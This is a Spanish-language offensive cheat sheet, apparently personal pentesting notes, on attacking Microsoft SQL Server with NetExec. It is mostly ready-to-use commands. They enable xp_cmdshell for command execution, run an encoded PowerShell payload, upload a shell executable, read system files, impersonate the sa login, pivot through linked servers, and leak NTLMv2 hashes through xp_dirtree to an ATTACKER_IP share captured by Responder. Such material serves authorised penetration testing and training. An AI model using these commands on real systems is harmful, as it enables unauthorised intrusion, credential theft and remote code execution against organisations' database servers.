---
tags:
  - windows
  - active-directory
  - MSSQL
  - netexec
  - enum
  - explotacion
  - lateral-movement
---
## Uso

NetExec incluye soporte nativo para MSSQL, permitiendo enumerar instancias, autenticarse con credenciales de dominio o SQL, ejecutar queries, habilitar `xp_cmdshell` para RCE, y realizar movimiento lateral a través de linked servers. MSSQL es frecuente en entornos corporativos y suele tener configuraciones inseguras.

Casos de uso principales:
- Autenticarse en MSSQL con credenciales de Windows o SQL
- Ejecutar comandos del sistema via `xp_cmdshell`
- Enumerar bases de datos, tablas y linked servers
- Leer archivos del sistema con `BULK INSERT` o `OPENROWSET`
- Impersonar usuarios de SQL con privilegios elevados

---

## Cheat Sheet

```bash
# Autenticación con usuario de dominio (Windows Auth)
nxc mssql <IP> -u <user> -p <pass> -d <dominio>

# Autenticación SQL local
nxc mssql <IP> -u sa -p <pass> --local-auth

# Listar bases de datos
nxc mssql <IP> -u <u> -p <p> -d <dom> -q 'SELECT name FROM master.dbo.sysdatabases'

# Ejecutar query arbitrario
nxc mssql <IP> -u <u> -p <p> -d <dom> -q 'SELECT @@version'

# Habilitar xp_cmdshell (requiere sysadmin)
nxc mssql <IP> -u <u> -p <p> -d <dom> -q "EXEC sp_configure 'show advanced options',1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;"

# Ejecutar comando OS via xp_cmdshell
nxc mssql <IP> -u <u> -p <p> -d <dom> --xp-cmd 'whoami'
nxc mssql <IP> -u <u> -p <p> -d <dom> --xp-cmd 'net user'
nxc mssql <IP> -u <u> -p <p> -d <dom> --xp-cmd 'powershell -enc <BASE64_PAYLOAD>'

# Enumerar linked servers
nxc mssql <IP> -u <u> -p <p> -d <dom> -q 'SELECT name FROM sys.servers'

# Ejecutar comando en linked server
nxc mssql <IP> -u <u> -p <p> -d <dom> -q "SELECT * FROM OPENQUERY([<LINKED_SERVER>], 'SELECT @@version')"

# Leer archivo del sistema
nxc mssql <IP> -u <u> -p <p> -d <dom> --get-file C:\\Windows\\win.ini /tmp/win.ini

# Subir archivo al servidor
nxc mssql <IP> -u <u> -p <p> -d <dom> --put-file /tmp/shell.exe C:\\Windows\\Temp\\shell.exe

# Capturar hash NTLMv2 con xp_dirtree (hacia responder)
nxc mssql <IP> -u <u> -p <p> -d <dom> -q "EXEC master..xp_dirtree '\\\\<ATTACKER_IP>\\share'"
# (Iniciar Responder en paralelo: sudo responder -I eth0)

# Impersonar usuario SQL con privilegios
nxc mssql <IP> -u <u> -p <p> -d <dom> -q "EXECUTE AS LOGIN='sa'; SELECT SYSTEM_USER"
```


Niveles de privilegio en MSSQL:
| Privilegio | Capacidad |
|---|---|
| `sysadmin` | Todo, incluyendo xp_cmdshell |
| `db_owner` | Control total de la BD |
| `IMPERSONATE` | Ejecutar como otro login |
| Usuario normal | Solo queries en BDs permitidas |

---

## Troubleshooting

**`Login failed for user`**
- Credenciales incorrectas o el usuario no tiene acceso a MSSQL
- Probar con `--local-auth` para SQL auth vs Windows auth
- Verificar que el puerto 1433 está abierto: `nmap -p 1433 <IP>`

**`xp_cmdshell` deshabilitado**
- Se necesita `sysadmin` para habilitarlo
- Verificar privilegios: `nxc mssql <IP> -u <u> -p <p> -q "SELECT IS_SRVROLEMEMBER('sysadmin')"`
- Si devuelve 0, buscar usuarios impersonables con:
  `SELECT name FROM sys.database_principals WHERE type='S'`

**Instancia MSSQL no en puerto 1433**
- Algunas instancias usan puertos dinámicos; escanear con:
  `nmap -p 1433,1434 --script ms-sql-info <IP>`
- El puerto 1434 UDP puede revelar instancias adicionales

**Fallo en linked server**
- El linked server puede requerir credenciales propias
- Verificar con: `EXEC sp_linkedservers`
- Puede necesitar `EXECUTE AT` en lugar de `OPENQUERY`

**RCE funciona pero no hay conectividad de vuelta**
- Firewall bloqueando conexiones salientes del servidor
- Usar `xp_cmdshell` para pivoting interno o upload de archivos como alternativa
- Comprobar si hay HTTP/HTTPS saliente para payload alternativo
